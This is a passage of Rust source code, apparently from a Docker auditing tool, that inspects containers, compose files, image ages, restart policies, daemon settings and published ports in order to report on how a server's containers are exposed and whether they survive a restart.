        if !claimed && !own.contains(&l.port) && !ports.iter().any(|p| p.host_port == l.port && p.proto == l.proto) {
            // the port of the service behind it isn't known here: 0
            ports.push(PortBinding { host_ip: ALL_BIND.into(), host_port: l.port, container_port: 0, proto: l.proto.clone() });
        }
    }
    let name = "a Swarm service".to_string();
    (!ports.is_empty()).then(|| Container {
        name,
        service: UNKNOWN_SERVICE.into(),
        running: true,
        ingress: true,
        ports,
        ..Default::default()
    })
}

/// `2026-12-13T13:11:16.090933806Z` → Unix time; Docker writes `0001-01-01T00:00:00Z` for "never".
pub fn docker_time(ts: &str) -> Option<i64> {
    sys::parse_iso_epoch(ts).filter(|t| *t > 0)
}

/// `stat -c '%s %n'` output → size per path.
fn parse_stat_sizes(out: &str) -> Vec<(String, u64)> {
    out.lines().filter_map(|l| l.split_once(' ').and_then(|(s, p)| Some((p.to_string(), s.parse().ok()?)))).collect()
}

/// The JSON of `docker container inspect` / `docker service inspect`. When one of the ids is gone by now (a container
/// that ended a moment ago), docker prints all the others and ends with an error: that answer counts too.
fn inspect_json(what: &str, ids: &[&str]) -> Option<String> {
    if ids.is_empty() {
        return None;
    }
    let ids = ids.iter().map(|id| util::shell_single_quote(id)).collect::<Vec<_>>().join(" ");
    ask(&format!("{} inspect {}", what, ids), PATIENCE, true, &|out| out.trim_start().starts_with('[') && out.contains('{'))
}

/// The first of these that exists in the project's folder is the file `docker compose` takes without `-f` …
const COMPOSE_NAMES: &[&str] = &["compose.yaml", "compose.yml", "docker-compose.yml", "docker-compose.yaml"];
/// … together with the first of these, when there is one.
const OVERRIDE_NAMES: &[&str] =
    &["compose.override.yml", "compose.override.yaml", "docker-compose.override.yml", "docker-compose.override.yaml"];

/// The files `docker compose` looks for by itself in the folder of this project.
fn usual_files<'a>(dir: &'a str, names: &'a [&str]) -> impl Iterator<Item = String> + 'a {
    names.iter().map(move |name| format!("{}/{}", dir.trim_end_matches('/'), name))
}

/// Without `-f`, `docker compose` would not take the files this project was started with: others were named, or one of the
/// usual ones was left out, like an override for the developer's machine that also opens the database. `existing`: which
/// of the usual files there are.
fn takes_other_files(files: &str, dir: &str, existing: &[String]) -> bool {
    let first = |names: &[&str]| usual_files(dir, names).find(|path| existing.contains(path));
    let taken: Vec<String> = first(COMPOSE_NAMES).into_iter().chain(first(OVERRIDE_NAMES)).collect();
    taken.join(",") != files
}

/// Prints the folders among its arguments that don't exist. One in a folder that can't be looked into is no such case.
const MISSING_FOLDERS: &str = r#"for d; do
  p=$d
  while [ -n "$p" ] && [ ! -e "$p" ]; do p=${p%/*}; done
  [ "$p" != "$d" ] && [ -x "${p:-/}" ] && printf '%s\n' "$d"
done"#;

/// Docker's plugin `docker compose`, where packages put it.
const COMPOSE_PLUGIN: &[&str] = &[
    "/usr/libexec/docker/cli-plugins/docker-compose",
    "/usr/lib/docker/cli-plugins/docker-compose",
    "/usr/local/lib/docker/cli-plugins/docker-compose",
    "/usr/local/libexec/docker/cli-plugins/docker-compose",
];

/// Is `docker-compose` the command for a project? Debian 11 and 12 only have that one next to their own Docker package.
/// `first`: version 1 started the project, which could do with other names for its containers. `plugin`, `program`: what
/// there is on this server.
fn is_standalone(first: bool, plugin: bool, program: bool) -> bool {
    program && (first || !plugin)
}

/// The containers in the output of `docker inspect`, with what only the disk can tell about their compose projects.
fn load_inspected(out: &str) -> Vec<Container> {
    let mut list = parse_inspect(out);
    let mut paths: Vec<String> = Vec::new();
    let mut dirs: Vec<String> = Vec::new();
    for dir in list.iter().filter(|c| c.compose.is_some()).map(|c| c.project_dir.as_str()) {
        paths.extend(usual_files(dir, COMPOSE_NAMES).chain(usual_files(dir, OVERRIDE_NAMES)));
        dirs.extend(dir.starts_with('/').then(|| dir.trim_end_matches('/').to_string()));
    }
    paths.sort();
    paths.dedup();
    dirs.sort();
    dirs.dedup();
    // with a time limit: a network share whose server is gone never answers
    let look = |some: Vec<String>| sys::read_script("for p; do [ -e \"$p\" ] && printf '%s\\n' \"$p\"; done", &some, 10).0;
    let existing: Vec<String> = proc::portions(&paths).into_iter().map(look).collect::<String>().lines().map(String::from).collect();
    let missing = |some: Vec<String>| sys::read_script(MISSING_FOLDERS, &some, 10).0;
    let missing: Vec<String> = proc::portions(&dirs).into_iter().map(missing).collect::<String>().lines().map(String::from).collect();
    let (plugin, program) = (COMPOSE_PLUGIN.iter().any(|p| Path::new(p).exists()), sys::command_exists("docker-compose"));
    for c in list.iter_mut() {
        let Some((files, _)) = &c.compose else {
            continue;
        };
        c.project_away = missing.iter().any(|dir| dir == c.project_dir.trim_end_matches('/'));
        c.other_files = if c.project_away {
            // which files there are is only known over there: the ones it was started with
            takes_other_files(files, &c.project_dir, &files.split(',').map(String::from).collect::<Vec<_>>())
        } else {
            takes_other_files(files, &c.project_dir, &existing)
        };
        c.standalone = is_standalone(c.standalone, plugin, program);
    }
    list
}

/// Every container with its state (`docker ps -aq`, then `docker container inspect`); `None` when Docker can't be asked.
pub fn list_containers() -> Option<Vec<Container>> {
    // all of them gone between the two commands: ask again
    for _ in 0..3 {
        let ids = docker_out("ps -aq")?;
        let ids: Vec<&str> = ids.split_whitespace().collect();
        if ids.is_empty() {
            return Some(Vec::new());
        }
        if let Some(out) = inspect_json("container", &ids) {
            return Some(load_inspected(&out));
        }
        if is_silent() {
            break;
        }
    }
    None
}

/// The compose files of the running containers: (path, text). The path is a label of the container, which its image can
/// set too: only a regular file counts, and only its first 256 KB.
fn read_compose_files(list: &[Container]) -> Vec<(String, String)> {
    let projects = list.iter().filter(|c| c.running).filter_map(|c| c.compose.as_ref());
    let mut paths: Vec<&str> = projects.flat_map(|(files, _)| files.split(',')).filter(|f| !f.is_empty()).collect();
    paths.sort();
    paths.dedup();
    let patterns: Vec<String> = paths.iter().map(|p| proc::exactly(p)).collect();
    let found = proc::read_files("", "text", &patterns).list;
    let of = |path: &str, pattern: &str| Some((path.to_string(), found.iter().find(|f| f.pattern == pattern)?.content.clone()));
    paths.iter().zip(&patterns).filter_map(|(path, pattern)| of(path, pattern)).collect()
}

/// Is one of them on a network that somebody made? Docker's own ones are bridges; the default network of a compose
/// project (`shop_default`) can be of any kind.
fn on_made_networks(list: &[Container]) -> bool {
    let dockers = |name: &str| matches!(name, "bridge" | "host" | "none" | "podman");
    list.iter().filter(|c| c.running).any(|c| c.attached.iter().any(|(name, _)| !dockers(name)))
}

/// The networks whose containers are machines of their own in the server's network: (name, driver).
fn own_networks(list: &[Container]) -> Vec<(String, String)> {
    if !on_made_networks(list) {
        return Vec::new();
    }
    docker_out("network ls --format '{{.Driver}} {{.Name}}'").map(|o| parse_own_networks(&o)).unwrap_or_default()
}

/// `macvlan lan` lines → (`lan`, `macvlan`), without the drivers that keep containers behind the server.
fn parse_own_networks(out: &str) -> Vec<(String, String)> {
    let rows = out.lines().filter_map(|l| l.trim().split_once(' '));
    rows.filter(|(driver, _)| matches!(*driver, "macvlan" | "ipvlan"))
        .map(|(driver, name)| (name.to_string(), driver.to_string()))
        .collect()
}

/// The networks `docker system prune` deletes and nothing brings back: made by hand, and used by no running container.
/// `docker compose up` creates its own ones again.
pub fn handmade_networks() -> Vec<String> {
    let label = |name: &str| format!("{{{{.Label \"{}\"}}}}", name);
    let cmd = format!("network ls --filter dangling=true --format '{{{{.Name}}}}\t{}'", label("com.docker.compose.network"));
    docker_out(&cmd).map(|o| parse_handmade_networks(&o)).unwrap_or_default()
}

/// `proxy<tab>` and `shop_default<tab>default` lines → the ones without a compose label. Swarm makes `docker_gwbridge`
/// again by itself.
fn parse_handmade_networks(out: &str) -> Vec<String> {
    let rows = out.lines().filter_map(|l| l.split_once('\t'));
    rows.filter(|(name, label)| label.trim().is_empty() && *name != "docker_gwbridge").map(|(name, _)| util::printable(name, 200)).collect()
}

fn own_addresses(c: &Container, networks: &[(String, String)]) -> Vec<String> {
    let of = |(name, ip): &(String, String)| {
        let (_, driver) = networks.iter().find(|(n, _)| n == name)?;
        Some(format!("{} ({} {})", if ip.is_empty() { "address not known" } else { ip }, driver, name))
    };
    c.attached.iter().filter_map(of).collect()
}

/// Every container, with what is needed to judge its ports: the compose `ports:` entries of the running ones, the
/// networks behind private addresses, and the age of its image (creating it again brings the newer one that waits). Swarm
/// services with ports on every node are entries of their own (`ingress`).
pub fn inspect_containers() -> Option<Vec<Container>> {
    let mut list = list_containers()?;
    if daemon_info().is_some_and(|i| i.podman) {
        list.iter_mut().for_each(|c| c.podman = true);
    }
    let files = read_compose_files(&list);
    let own_networks = own_networks(&list);
    for c in list.iter_mut().filter(|c| c.running) {
        if let Some((mine, service)) = &c.compose {
            let mine: Vec<_> = mine.split(',').filter_map(|f| files.iter().find(|(path, _)| path == f)).collect();
            c.compose_ports = mine.iter().flat_map(|(path, text)| compose_ports(text, path, service)).collect();
            // `Some(true)` is the greatest: one of the files is enough
            c.compose_builds = mine.iter().filter_map(|(_, text)| compose_builds(text, service)).max();
        }
        c.own_address = own_addresses(c, &own_networks);
    }
    let private = |p: &&PortBinding| reach(&p.host_ip) == Reach::Address;
    if list.iter().any(|c| c.running && c.ports.iter().any(|p| private(&p))) {
        let addrs = util::exec("ip -o addr show 2>/dev/null", false, false).1;
        let routes = util::exec("ip -o route show default 2>/dev/null", false, false).1;
        let dmi = |name: &str| std::fs::read_to_string(format!("/sys/class/dmi/id/{}", name)).unwrap_or_default().trim().to_string();
        let cloud = cloud_name(&dmi("sys_vendor"), &dmi("product_name"), &dmi("product_version"), &dmi("chassis_asset_tag"));
        for c in list.iter_mut() {
            c.networks =
                c.ports.iter().filter(private).map(|p| (p.host_ip.clone(), network_of(&p.host_ip, &addrs, &routes, cloud))).collect();
            c.networks.dedup();
        }
    }
    if let Some(info) = daemon_info().filter(|i| i.swarm) {
        let services = if info.swarm_manager { docker_out("service ls -q") } else { None };
        match services {
            Some(ids) => {
                let ids: Vec<&str> = ids.split_whitespace().collect();
                list.extend(inspect_json("service", &ids).iter().flat_map(|o| parse_services(o)));
            }
            None => list.extend(unclaimed_ports(&firewall::listening_sockets(), &list, &load_daemon_ports())),
        }
    }
    load_images(&mut list);
    Some(list)
}

// ---------------------------------------------------------------------------------------------------------------------
// Images: how old is the software a container runs?
// ---------------------------------------------------------------------------------------------------------------------

/// One row of `docker image ls`: an image under one of its names.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Image {
    pub id: String,
    /// `repository:tag` as Docker shows it (`nginx:1.27`, `ghcr.io/x/app:latest`); `<none>:<none>` without a name.
    pub name: String,
    /// When it was built (Unix time); `None` for an image built without a date.
    pub built: Option<i64>,
    /// It has no digest under this name, as when it was built on this server, or loaded from a file. Where Docker keeps
    /// its images in containerd, each one has a digest, but the list shows it for one of several names only.
    pub local: bool,
}

/// `-a`: from Docker 29 on, the list leaves out images that lost their name to a newer one, and those are the ones a
/// container still runs when a newer image is waiting.
const IMAGE_LS: &str = "image ls -a --no-trunc --format '{{.ID}}\t{{.Repository}}\t{{.Tag}}\t{{.CreatedAt}}\t{{.Digest}}'";
/// 2013-01-01: Docker did not exist before. Reproducible builds stamp their images with 1970 or 1980, which is no age.
const FIRST_BUILD: i64 = 1_356_998_400;
/// From this age on an image has missed months of fixes, for the software in it and for the system underneath.
pub const IMAGE_OLD_DAYS: i64 = 180;

/// `2025-04-16 14:50:31 +0000 UTC` (`docker image ls`, in the time zone of the caller) → Unix time.
pub fn image_time(created: &str) -> Option<i64> {
    let mut words = created.split_whitespace();
    let (date, time, offset) = (words.next()?, words.next()?, words.next().unwrap_or("+0000"));
    sys::parse_iso_epoch(&format!("{}T{}{}", date, time, offset)).filter(|t| *t >= FIRST_BUILD)
}

/// `sha256:96868d…<TAB>nginx<TAB>1.27-alpine<TAB>2025-04-16 14:50:31 +0000 UTC<TAB>sha256:65645c…`, one line per name
/// of an image.
pub fn parse_images(out: &str) -> Vec<Image> {
    out.lines()
        .filter_map(|l| {
            let mut cols = l.split('\t');
            let (id, repo, tag, created) = (cols.next()?, cols.next()?, cols.next()?, cols.next()?);
            // Podman writes the whole name (docker.io/library/nginx) where Docker writes nginx
            let name = format!("{}:{}", repo, tag);
            let name = util::printable(&image_ref(&name).unwrap_or(name), 4_096);
            let local = cols.next().is_some_and(|digest| digest.trim() == "<none>");
            Some(Image { id: id.trim().to_string(), name, built: image_time(created), local })
        })
        .collect()
}

/// The name `docker image ls` shows for the image a container was created from: `nginx` → `nginx:latest`,
/// `docker.io/library/redis:7` → `redis:7`. `None` when that name can never point to a newer image: an image id, or a
/// name pinned by digest.
pub fn image_ref(image: &str) -> Option<String> {
    let is_id = image.starts_with("sha256:") || (image.len() >= 12 && image.chars().all(|c| c.is_ascii_hexdigit()));
    if image.is_empty() || image.contains('@') || is_id {
        return None;
    }
    let hub = image.strip_prefix("docker.io/").or_else(|| image.strip_prefix("index.docker.io/")).unwrap_or(image);
    let short = hub.strip_prefix("library/").unwrap_or(hub);
    let tagged = short.rsplit('/').next().unwrap_or(short).contains(':');
    Some(if tagged { short.to_string() } else { format!("{}:latest", short) })
}

/// Give each container the build time of its image, and the newer image that waits under the same name.
pub fn apply_images(containers: &mut [Container], images: &[Image]) {
    let bare = |id: &str| id.trim_start_matches("sha256:").to_string();
    for c in containers.iter_mut() {
        let mine = |i: &&Image| bare(&i.id) == bare(&c.image_id);
        c.image_built = images.iter().find(mine).and_then(|i| i.built);
        let named = image_ref(&c.image);
        c.image_local = named.is_some() && images.iter().any(|i| mine(&i)) && images.iter().filter(mine).all(|i| i.local);
        c.image_newer = named
            .and_then(|name| images.iter().find(|i| i.name == name))
            .filter(|i| bare(&i.id) != bare(&c.image_id))
            .and_then(|i| i.built)
            .filter(|built| c.image_built.is_some_and(|mine| *built > mine));
    }
}

/// Look up the images of these containers (see `apply_images`).
pub fn load_images(containers: &mut [Container]) {
    if !containers.is_empty()
        && let Some(out) = docker_out(IMAGE_LS)
    {
        apply_images(containers, &parse_images(&out));
    }
}

/// `45 days`, `7 months`, `2.4 years`.
pub fn age_label(days: i64) -> String {
    match days {
        d if d < 1 => "less than a day".to_string(),
        1 => "1 day".to_string(),
        d if d < 60 => format!("{} days", d),
        d if d < 730 => format!("{} months", d / 30),
        d => format!("{:.1} years", d as f64 / 365.25),
    }
}

/// An image name that fits a table: the end (`…/project/app:1.2`) says more than the registry in front.
fn short_image(image: &str) -> String {
    const MAX: usize = 46;
    let count = image.chars().count();
    if count <= MAX { image.to_string() } else { format!("…{}", image.chars().skip(count - MAX + 1).collect::<String>()) }
}

/// What a restart of the Docker daemon does to the containers.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct RestartFacts {
    pub running: usize,
    /// Running containers without a restart policy (`no`, the default of `docker run` and compose): when the daemon
    /// restarts or the server reboots, they stay stopped.
    pub stay_stopped: Vec<String>,
    /// The ones among them started with `--rm`: Docker deletes them when they stop, there is nothing left to start.
    pub temporary: Vec<String>,
    /// Running containers with `on-failure`: Docker starts them again only if they stopped with an error (a non-zero
    /// exit code), which depends on how the program takes the stop signal.
    pub on_failure: Vec<String>,
    /// What running containers keep in memory only: `db /var/lib/postgresql/data`. Gone once they stop.
    pub in_memory: Vec<String>,
    /// Containers that are stopped now and start with the daemon (see `starts_with_docker`), live-restore or not.
    pub revived: Vec<String>,
    /// The running daemon has live-restore on: containers keep running while it restarts.
    pub live_restore: bool,
}

/// The first `limit` names and how many more there are: `a, b, … (+3)`.
fn short_list<S: AsRef<str>>(names: &[S], limit: usize) -> String {
    let shown = names.iter().take(limit).map(|n| n.as_ref()).collect::<Vec<_>>().join(", ");
    if names.len() > limit { format!("{}, … (+{})", shown, names.len() - limit) } else { shown }
}

/// What these containers keep in memory (`--tmpfs`): `db /var/lib/postgresql/data`. Without the folders every program uses
/// for what may go away.
fn in_memory(list: &[&Container]) -> Vec<String> {
    let scratch =
        |dir: &str| ["/tmp", "/run", "/var/run", "/var/tmp", "/var/lock", "/dev/shm"].iter().any(|s| Path::new(dir).starts_with(s));
    let of = |c: &&Container| {
        let kept = c.mounts.iter().filter(|m| m.kind == "tmpfs" && !scratch(&m.target)).map(|m| m.target.as_str()).collect::<Vec<_>>();
        (!kept.is_empty()).then(|| format!("{} {}", c.name, kept.join(" ")))
    };
    list.iter().filter_map(of).collect()
}

/// It is stopped, and starts when Docker starts, after a reboot and after an update of Docker as well. The policy `always`
/// does not care that somebody stopped it by hand, and `on-failure` only looks at how it ended; `unless-stopped` stays down.
pub fn starts_with_docker(c: &Container) -> bool {
    let wanted = match c.restart.as_str() {
        "always" => true,
        "on-failure" => c.exit_code != 0,
        _ => false,
    };
    wanted && !c.running && !c.ingress && c.service.is_empty() && !c.pod && c.started.is_some()
}

impl RestartFacts {
    /// Running containers that are not sure to come back by themselves.
    pub fn not_back(&self) -> usize {
        self.stay_stopped.len() + self.on_failure.len()
    }

    /// Containers that may not be after a restart what they are now.
    pub fn at_risk(&self) -> usize {
        self.not_back() + self.revived.len()
    }

    /// `Docker also starts 1 that is stopped now, by its restart policy: db-old`. Empty when there is none.
    pub fn revival(&self, limit: usize) -> String {
        let what = match self.revived.len() {
            0 => return String::new(),
            1 => "1 that is stopped now, by its restart policy".to_string(),
            n => format!("{} that are stopped now, by their restart policy", n),
        };
        format!("Docker also starts {}: {}", what, short_list(&self.revived, limit))
    }

    /// What a reboot does beyond a short outage. `None`: afterwards the same containers run as now.
    pub fn after_reboot(&self, limit: usize) -> Option<String> {
        let stop = (self.not_back() > 0).then(|| format!("the {} running container(s) stop too: {}", self.running, self.outcome(limit)));
        let start = Some(self.revival(limit)).filter(|text| !text.is_empty());
        let parts: Vec<String> = stop.into_iter().chain(start).collect();
        (!parts.is_empty()).then(|| parts.join("; "))
    }

    /// `2 of them will STAY stopped, for lack of a restart policy: a, b; c (restart policy on-failure) only comes back
    /// if it stopped with an error`. Empty when every running container has `always` / `unless-stopped`.
    pub fn outcome(&self, limit: usize) -> String {
        let mut parts = Vec::new();
        let stay: Vec<&String> = self.stay_stopped.iter().filter(|n| !self.temporary.contains(n)).collect();
        if !stay.is_empty() {
            parts.push(format!("{} of them will STAY stopped, for lack of a restart policy: {}", stay.len(), short_list(&stay, limit)));
        }
        if !self.temporary.is_empty() {
            parts.push(format!(
                "{} of them will be GONE (started with --rm, so Docker deletes them when they stop): {}",
                self.temporary.len(),
                short_list(&self.temporary, limit)
            ));
        }
        if !self.on_failure.is_empty() {
            let verb = if self.on_failure.len() == 1 { "only comes back if it" } else { "only come back if they" };
            parts.push(format!("{} (restart policy on-failure) {} stopped with an error", short_list(&self.on_failure, limit), verb));
        }
        parts.join("; ")
    }

    /// What restarting the daemon does to the containers, in one sentence.
    pub fn effect(&self) -> String {
        let lost = match self.in_memory.as_slice() {
            [] => String::new(),
            list => format!("; what they keep in memory only (tmpfs) is lost: {}", short_list(list, 4)),
        };
        let mut text = if self.running == 0 {
            "no container is running now".to_string()
        } else if self.live_restore {
            format!("live-restore is on, so the {} running container(s) keep running", self.running)
        } else if self.not_back() == 0 {
            format!("the {} running container(s) stop for a moment and come back by themselves (restart policy){}", self.running, lost)
        } else {
            format!("the {} running container(s) stop; {}{}", self.running, self.outcome(6), lost)
        };
        if !self.revived.is_empty() {
            text.push_str(&format!("; {}", self.revival(6)));
        }
        text
    }

    /// What it breaks, for a question.
    fn breaks(&self) -> String {
        let mut parts = Vec::new();
        if self.running > 0 && !self.live_restore {
            parts.push(match (self.not_back(), self.temporary.is_empty()) {
                (0, _) => "a short outage of every container".to_string(),
                (_, true) => "an outage, and those containers stay down until you start them (docker start <name>)".to_string(),
                (_, false) => "an outage, and those containers stay down until you start them (docker start <name>); the ones started \
                               with --rm have to be run again from scratch"
                    .to_string(),
            });
        }
        if !self.revived.is_empty() {
            parts.push(
                "a container that was stopped because another one has taken over runs next to it: with the same data folder, two \
                 databases destroy it (to keep it down: docker update --restart no <name>)"
                    .to_string(),
            );
        }
        if parts.is_empty() { "nothing".to_string() } else { parts.join("; ") }
    }
}

pub fn restart_facts(containers: &[Container], live_restore: bool) -> RestartFacts {
    let running: Vec<&Container> = containers.iter().filter(|c| c.running && !c.ingress).collect();
    let names = |keep: &dyn Fn(&Container) -> bool| running.iter().filter(|c| keep(c)).map(|c| c.name.clone()).collect();
    // Swarm and Kubernetes start their containers again themselves, without a restart policy
    let no_policy =
        |c: &Container| c.service.is_empty() && !c.pod && !matches!(c.restart.as_str(), "always" | "unless-stopped" | "on-failure");
    RestartFacts {
        running: running.len(),
        stay_stopped: names(&no_policy),
        temporary: names(&|c| no_policy(c) && c.auto_remove),
        on_failure: names(&|c| c.restart == "on-failure"),
        in_memory: in_memory(&running),
        revived: containers.iter().filter(|c| starts_with_docker(c)).map(|c| c.name.clone()).collect(),
        live_restore,
    }
}

/// `None` when Docker isn't installed or its daemon can't be asked.
pub fn load_restart_facts() -> Option<RestartFacts> {
    if !sys::command_exists("docker") {
        return None;
    }
    Some(restart_facts(&list_containers()?, daemon_info().is_some_and(|i| i.live_restore)))
}

/// DOCKER-USER rules besides the default (`None`: iptables needs root).
pub fn docker_user_rules() -> Option<usize> {
    sys::exec_root_noninteractive("iptables -S DOCKER-USER").map(|o| count_docker_user_rules(&o))
}

/// What the daemon's settings make of a port published without an address (see `BindDefaults`).
pub fn load_bind_defaults() -> BindDefaults {
    bind_defaults(settings().effective().as_ref())
}

/// The daemon was told to write no firewall rules (`"iptables": false`, `--iptables=false`). What a container
/// publishes is then served by docker-proxy alone and passes through the host's firewall like any other port, and
/// containers reach the internet only through NAT rules the admin keeps.
pub fn iptables_off(doc: Option<&Value>, dockerd: &Dockerd) -> bool {
    let all: Vec<DaemonFlag> = dockerd.next.iter().chain(&dockerd.only_running).cloned().collect();
    effective(doc, &all).is_some_and(|d| d["iptables"].as_bool() == Some(false))
}

/// `iptables_off` of this host. Rootless Docker counts too: a user's process can't write firewall rules, its ports are
/// ordinary listeners.
pub fn load_iptables_off() -> bool {
    let s = settings();
    s.engine == Engine::Rootless || rootless_podman(daemon_info()) || iptables_off(s.doc.as_ref(), &s.dockerd)
}

fn rootless_podman(info: Option<&DaemonInfo>) -> bool {
    info.is_some_and(|i| i.podman && i.has("rootless"))
}

/// `-H tcp://0.0.0.0:2375` / `--host=tcp://:2376` on a dockerd command line, as `0.0.0.0:2375`.
pub fn flag_tcp_hosts(dockerd: &Dockerd) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let hosts = dockerd.next.iter().chain(&dockerd.only_running).filter(|f| f.key == "hosts");
    for h in hosts.filter_map(|f| f.value.strip_prefix("tcp://")) {
        let addr = if h.starts_with(':') { format!("{}{}", ALL_BIND, h) } else { h.to_string() };
        if !out.contains(&addr) {
            out.push(addr);
        }
    }
    out
}

/// Ports dockerd listens on for itself: its API, its metrics endpoint, Swarm's control ports. ufw filters those like
/// any listener. Every other port dockerd holds is one it publishes for a container (it keeps the port itself when
/// the userland proxy is off, and for Swarm services), and those go past ufw.
pub fn daemon_ports(doc: Option<&Value>, api: &[String]) -> Vec<u16> {
    let port = |addr: &str| addr.rsplit_once(':').and_then(|(_, p)| p.parse::<u16>().ok());
    let mut out: Vec<u16> = api.iter().filter_map(|a| port(a)).collect();
    out.extend(doc.and_then(|d| d.get("metrics-addr")).and_then(Value::as_str).and_then(port));
    out.extend([2377, 7946]);
    out.sort();
    out.dedup();
    out
}

/// `daemon_ports` of this host.
pub fn load_daemon_ports() -> Vec<u16> {
    let s = settings();
    let doc = s.effective();
    let mut api = tcp_hosts(doc.as_ref());
    api.extend(flag_tcp_hosts(&s.dockerd));
    api.extend(["0.0.0.0:2375".to_string(), "0.0.0.0:2376".to_string()]);
    daemon_ports(doc.as_ref(), &api)
}

/// When a process started, in seconds since the epoch: the boot time (`btime` in /proc/stat) plus its start tick
/// (field 22 of /proc/<pid>/stat; the command name in field 2 may hold spaces and brackets).
pub fn process_start(pid_stat: &str, proc_stat: &str, ticks_per_sec: u64) -> Option<u64> {
    let after_name = pid_stat.rsplit_once(')')?.1;
    let ticks: u64 = after_name.split_whitespace().nth(19)?.parse().ok()?;
    let boot: u64 = proc_stat.lines().find_map(|l| l.strip_prefix("btime "))?.trim().parse().ok()?;
    Some(boot + ticks / ticks_per_sec.max(1))
}

/// When a file was written, or put in its place: a copy that comes back with its old date (`sq linux history undo`, `mv`)
/// is as new for Docker as one that was just written. Of a link, its target counts as well.
fn changed_at(path: &str) -> Option<u64> {
    use std::os::unix::fs::MetadataExt;
    let of = |m: std::fs::Metadata| m.mtime().max(m.ctime());
    let times = [std::fs::metadata(path), std::fs::symlink_metadata(path)];
    times.into_iter().flatten().map(of).max()?.try_into().ok()
}

/// daemon.json was changed after the running dockerd started: the daemon has not read it yet.
fn config_newer_than_daemon(path: &str, pid: Option<u32>) -> bool {
    let (Some(changed), Some(pid)) = (changed_at(path), pid) else {
        return false;
    };
    let ticks = util::exec("getconf CLK_TCK 2>/dev/null", false, false).1.trim().parse().unwrap_or(100);
    let boot = std::fs::read_to_string("/proc/stat").unwrap_or_default();
    process_start(&read_proc(pid, "stat"), &boot, ticks).is_some_and(|started| changed > started)
}

fn read_containers(rootless: bool) -> Option<Vec<Container>> {
    let mut list = inspect_containers()?;
    let paths: Vec<String> = list.iter().filter(|c| !c.path.is_empty()).map(|c| util::shell_single_quote(&c.path)).collect();
    let mut sizes = Vec::new();
    for some in paths.chunks(200) {
        // `; exit 0`: one missing log file (deleted by hand) must not hide the sizes of all the others.
        let script = format!("stat -c '%s %n' {} 2>/dev/null; exit 0", some.join(" "));
        let out = if rootless { Some(util::exec(&script, false, false).1) } else { sys::exec_root_noninteractive(&script) };
        sizes.extend(out.iter().flat_map(|o| parse_stat_sizes(o)));
    }
    for c in list.iter_mut() {
        c.bytes = sizes.iter().find(|(p, _)| *p == c.path).map(|(_, s)| *s);
        // whose process it is on this server matters where the container can write to important folders. The process id
        // belongs to this container only if its control group says so.
        if c.running && c.pid > 0 && c.mounts.iter().any(|m| host_power(&m.source).is_some()) && read_proc(c.pid, "cgroup").contains(&c.id)
        {
            c.uid = process_owner(&read_proc(c.pid, "status")).map(|(uid, _)| uid);
        }
    }
    Some(list)
}

/// Where the dockerd of this server comes from: who sends its security fixes?
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub enum Source {
    /// Not looked up, or not known.
    #[default]
    Unknown,
    /// `docker-ce`, Docker's own package.
    Docker,
    /// `docker.io` or `moby-engine`: the distribution keeps it safe as long as the release is supported.
    Distribution,
    /// No package owns it: a static build someone copied here.
    Copied,
}

/// `dpkg-query -W -f='${db:Status-Status} ${Package}\n' docker-ce docker.io moby-engine`. A removed package stays in
/// the list as `config-files`.
pub fn parse_source(out: &str) -> Source {
    let has = |name: &str| out.lines().any(|l| l.trim() == format!("installed {}", name));
    if has("docker-ce") {
        Source::Docker
    } else if has("docker.io") || has("moby-engine") {
        Source::Distribution
    } else {
        Source::Copied
    }
}

/// The unit or cron file among `files` (path, text) that starts this container: a line names the container and runs
/// docker, or it runs docker compose and the file names the folder of the project.
pub fn started_by<'a>(c: &Container, files: &'a [(String, String)]) -> Option<&'a str> {
    let word = |line: &str, name: &str| line.split(|c: char| !(c.is_ascii_alphanumeric() || "_.-/".contains(c))).any(|w| w == name);
    let runs = |line: &str| !line.trim_start().starts_with('#') && (line.contains("docker") || line.contains("podman"));
    files
        .iter()
        .find(|(_, text)| {
            text.lines().any(|l| runs(l) && word(l, &c.name))
                || (!c.project_dir.is_empty()
                    && text.lines().any(|l| runs(l) && l.contains("compose"))
                    && text.lines().any(|l| l.contains(&c.project_dir)))
        })
        .map(|(path, _)| path.as_str())
}

/// The admin's own units and cron jobs.
fn starter_files() -> Vec<(String, String)> {
    let mut out = Vec::new();
    for (dir, ext) in [("/etc/systemd/system", ".service"), ("/etc/cron.d", "")] {
        let mut names: Vec<String> =
            std::fs::read_dir(dir).into_iter().flatten().flatten().filter_map(|e| e.file_name().into_string().ok()).collect();
        names.sort();
        for path in names.iter().filter(|n| n.ends_with(ext)).map(|n| format!("{}/{}", dir, n)) {
            if let Ok(text) = sys::read_text(&path) {
                out.push((path, text));
            }
        }
    }
    out.extend(sys::read_text("/etc/crontab").ok().map(|t| ("/etc/crontab".to_string(), t)));
    let user_jobs = sys::exec_root_noninteractive("cat /var/spool/cron/crontabs/* 2>/dev/null; exit 0");
    out.extend(user_jobs.map(|t| ("a user's crontab".to_string(), t)));
    out
}

#[derive(Debug, Default, Clone, PartialEq)]
pub struct DockerState {
    pub installed: bool,
    pub running: bool,
    pub engine: Engine,
    /// Next to the rootless Docker of this user, the system's own one runs too (and is not what `docker` talks to).
    pub system_too: bool,
    /// Users whose own rootless Docker runs here as well.
    pub rootless_of: Vec<String>,
    /// Where the `docker` command of this user leads instead of to the Docker that is looked at.
    pub elsewhere: Option<String>,
    /// systemd doesn't run this system (a container, WSL, another init): Docker is started by its init script.
    pub no_systemd: bool,
    /// The `docker` command talks to a daemon outside of this system (its socket is mounted into this container): the
    /// host name of that machine.
    pub outside: Option<String>,
    /// Only the `docker` command is here, no daemon.
    pub client_only: bool,
    /// The file with the daemon's settings (empty: `DAEMON_JSON`).
    pub config_path: String,
    /// How dockerd is started: options there win over daemon.json, or keep Docker from starting at all.
    pub dockerd: Dockerd,
    /// Parsed daemon.json; `None` when the file doesn't exist.
    pub daemon_json: Option<Value>,
    pub daemon_json_error: Option<String>,
    /// What `dockerd --validate` says about daemon.json and those options.
    pub verdict: Verdict,
    /// `None` when the docker CLI is not reachable (needs root or the docker group).
    pub containers: Option<Vec<Container>>,
    /// Docker runs, but a question to it ran into the time limit.
    pub silent: bool,
    /// The ports of Swarm's routing mesh, an entry per service.
    pub ingress: Vec<Container>,
    /// This node runs Swarm services but only managers know their ports, and finding them needs root.
    pub mesh_unknown: bool,
    /// Containers without a restart policy that a unit or a cron job starts: (container, file).
